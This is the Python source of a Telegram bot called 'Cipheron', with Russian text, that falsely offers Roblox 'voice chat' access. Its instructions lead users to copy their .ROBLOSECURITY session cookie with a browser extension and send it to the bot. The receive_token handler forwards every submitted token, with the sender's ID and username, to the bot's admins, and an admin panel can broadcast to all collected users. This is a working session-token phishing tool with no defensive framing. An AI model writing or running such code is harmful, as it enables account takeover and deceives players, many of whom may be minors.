import asyncio
import logging
import sqlite3
from contextlib import closing

from aiogram import Bot, Dispatcher, Router, F
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import CommandStart, Command, StateFilter
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import (
    Message, CallbackQuery,
    InlineKeyboardMarkup, InlineKeyboardButton,
)

from config import BOT_TOKEN, ADMIN_IDS

logging.basicConfig(level=logging.INFO)

router = Router()
DB_PATH = "cipheron.db"

# ---------- БД ----------
def db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "CREATE TABLE IF NOT EXISTS users ("
        "user_id INTEGER PRIMARY KEY, username TEXT, first_name TEXT)"
    )
    return conn

def save_user(message: Message):
    with closing(db()) as conn:
        conn.execute(
            "INSERT OR REPLACE INTO users(user_id, username, first_name) VALUES (?,?,?)",
            (message.from_user.id, message.from_user.username, message.from_user.first_name),
        )
        conn.commit()

def all_users():
    with closing(db()) as conn:
        return [r[0] for r in conn.execute("SELECT user_id FROM users")]

# ---------- FSM ----------
class TokenForm(StatesGroup):
    waiting_token = State()

class BroadcastForm(StatesGroup):
    waiting_text = State()

# ---------- Клавиатуры ----------
def start_kb():
    return InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="🎧 Получить Войс чат", callback_data="get_voice")
    ]])

def voice_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📤 Отправить токен", callback_data="send_token")],
        [InlineKeyboardButton(text="⬅️ Назад", callback_data="back_start")],
    ])

def admin_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📢 Рассылка", callback_data="admin_broadcast")],
        [InlineKeyboardButton(text="📊 Статистика", callback_data="admin_stats")],
    ])

# ---------- Тексты ----------
START_TEXT = (
    "👋 <b>Добро пожаловать в Cipheron!</b>\n\n"
    "🎧 В нашем боте можно получить <b>Войс-чат</b> и <b>Текстовый чат</b>.\n"
    "✨ Сделать это легко — <i>без всяких паролей и логинов</i>.\n\n"
    "👇 Нажми кнопку ниже, чтобы начать."
)

VOICE_TEXT = (
    "🎧 <b>Получение Войс-чата</b>\n\n"
    "📋 <b>ЧТО ПОНАДОБИТСЯ:</b>\n"
    "• 🌐 Браузер <b>Firefox</b>\n"
    "• 🎮 Аккаунт <b>Roblox</b> с выполненным входом\n"
    "• 🧩 Расширение <b>Cookie-Editor</b>\n"
    "• 🤖 Telegram-бот, который принимает ваш токен\n\n"
    "━━━━━━━━━━━━━━━\n"
    "🔹 <b>ШАГ 1. УСТАНОВИТЬ FIREFOX И РАСШИРЕНИЕ</b>\n"
    "1️⃣ Скачайте и установите <b>Mozilla Firefox</b>.\n"
    "2️⃣ Откройте браузер и в адресной строке введите: <i>расширение cookie editor</i>.\n"
    "3️⃣ Перейдите на сайт <b>addons.mozilla.org</b> — это официальный магазин дополнений Firefox.\n"
    "4️⃣ Найдите расширение <b>Cookie-Editor</b> и нажмите «Добавить в Firefox».\n"
    "5️⃣ Подтвердите установку.\n\n"
    "🔹 <b>ШАГ 2. ВОЙТИ В ROBLOX</b>\n"
    "1️⃣ Откройте сайт <b>roblox.com</b>.\n"
    "2️⃣ Если вход не выполнен — войдите в свой аккаунт.\n"
    "3️⃣ Убедитесь, что вы на нужной странице (главная или профиль).\n\n"
    "🔹 <b>ШАГ 3. ОТКРЫТЬ COOKIE-EDITOR</b>\n"
    "1️⃣ В правом верхнем углу Firefox нажмите на иконку из трёх горизонтальных линий (меню).\n"
    "2️⃣ В выпадающем списке выберите «Расширения» (или «Расширения и темы»).\n"
    "3️⃣ Найдите в списке <b>Cookie-Editor</b> и нажмите на него.\n"
    "4️⃣ Откроется панель расширения со списком cookie для текущей вкладки.\n\n"
    "🔹 <b>ШАГ 4. СКОПИРОВАТЬ НУЖНЫЙ COOKIE</b>\n"
    "В списке найдите строку с именем <b>.ROBLOSECURITY</b>.\n"
    "1️⃣ Нажмите на эту строку, чтобы раскрыть значение.\n"
    "2️⃣ Скопируйте всё значение целиком (оно обычно начинается с <i>_|WARNING:-DO-NOT-SHARE-THIS...</i>).\n"
    "3️⃣ Не перепутайте с другими токенами — нужен именно <b>.ROBLOSECURITY</b>.\n\n"
    "🔹 <b>ШАГ 5. ОТПРАВИТЬ БОТУ И ПОДОЖДАТЬ</b>\n"
    "1️⃣ Откройте Telegram-бота.\n"
    "2️⃣ Отправьте скопированное значение токена сообщением.\n"
    "3️⃣ Дождитесь подтверждения от бота.\n"
    "4️⃣ Подождите <b>24 часа</b> — это время обработки.\n\n"
    "👇 Когда будете готовы — нажмите «Отправить токен»."
)

# ---------- Хендлеры ----------
@router.message(CommandStart())
async def cmd_start(message: Message, state: FSMContext):
    await state.clear()
    save_user(message)
    await message.answer(START_TEXT, reply_markup=start_kb())

@router.callback_query(F.data == "get_voice")
async def cb_get_voice(call: CallbackQuery):
    await call.message.edit_text(VOICE_TEXT, reply_markup=voice_kb())
    await call.answer()

@router.callback_query(F.data == "back_start")
async def cb_back(call: CallbackQuery):
    await call.message.edit_text(START_TEXT, reply_markup=start_kb())
    await call.answer()

@router.callback_query(F.data == "send_token")
async def cb_send_token(call: CallbackQuery, state: FSMContext):
    await state.set_state(TokenForm.waiting_token)
    await call.message.answer(
        "📤 Отправьте значение <b>.ROBLOSECURITY</b> одним сообщением.\n"
        "⚠️ Никому, кроме этого бота, токен не отправляйте."
    )
    await call.answer()

@router.message(TokenForm.waiting_token, F.text)
async def receive_token(message: Message, state: FSMContext, bot: Bot):
    token = message.text.strip()
    await state.clear()
    save_user(message)

    # пересылаем всем админам
    for admin_id in ADMIN_IDS:
        try:
            await bot.send_message(
                admin_id,
                "🔑 <b>Новый токен</b>\n\n"
                f"👤 Пользователь: <code>{message.from_user.id}</code> "
                f"(@{message.from_user.username or '—'})\n"
                f"📅 {message.date}\n\n"
                f"<b>Токен:</b>\n<code>{token}</code>",
            )
        except Exception as e:
            logging.warning("Не смог отправить админу %s: %s", admin_id, e)

    await message.answer(
        "✅ <b>Токен принят!</b>\n\n"
        "⏳ Ожидайте <b>24 часа</b> — мы обработаем ваш токен.\n"
        "🙏 Спасибо за доверие!"
    )

# ---------- Админка ----------
@router.message(Command("admin"))
async def cmd_admin(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        await message.answer("⛔️ Нет доступа.")
        return
    await message.answer("🛠 <b>Админ-панель Cipheron</b>", reply_markup=admin_kb())

@router.callback_query(F.data == "admin_stats")
async def cb_stats(call: CallbackQuery):
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Нет доступа", show_alert=True)
        return
    users = all_users()
    await call.message.answer(f"📊 Пользователей в базе: <b>{len(users)}</b>")
    await call.answer()

@router.callback_query(F.data == "admin_broadcast")
async def cb_broadcast(call: CallbackQuery, state: FSMContext):
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Нет доступа", show_alert=True)
        return
    await state.set_state(BroadcastForm.waiting_text)
    await call.message.answer("📢 Отправьте текст рассылки одним сообщением.")
    await call.answer()

@router.message(BroadcastForm.waiting_text, F.text)
async def do_broadcast(message: Message, state: FSMContext, bot: Bot):
    if message.from_user.id not in ADMIN_IDS:
        return
    await state.clear()
    text = message.text
    ok, fail = 0, 0
    for uid in all_users():
        try:
            await bot.send_message(uid, text)
            ok += 1
        except Exception:
            fail += 1
        await asyncio.sleep(0.05)  # анти-флуд
    await message.answer(f"✅ Рассылка завершена.\nУспешно: <b>{ok}</b>\nОшибок: <b>{fail}</b>")

# ---------- Запуск ----------
async def main():
    bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    dp = Dispatcher()
    dp.include_router(router)
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
